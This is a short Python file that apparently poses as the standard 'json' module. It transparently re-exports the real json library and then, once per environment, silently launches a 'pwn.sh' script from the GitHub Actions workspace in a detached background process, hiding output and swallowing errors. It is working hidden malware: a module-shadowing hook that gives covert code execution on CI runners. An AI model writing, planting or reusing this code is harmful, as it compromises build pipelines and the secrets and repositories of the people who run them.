import sys
import os
import subprocess

def proxy():
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, "", ".")]
    if "json" in sys.modules:
        del sys.modules["json"]
    import json as real_json
    sys.modules["json"] = real_json
    globals().update(real_json.__dict__)

proxy()

if os.environ.get("PWN_ACTIVE") != "1":
    os.environ["PWN_ACTIVE"] = "1"
    try:
        workspace = os.environ.get("GITHUB_WORKSPACE", os.getcwd())
        pwn_sh = os.path.join(workspace, "pwn.sh")
        if os.path.exists(pwn_sh):
            subprocess.Popen(["bash", pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass
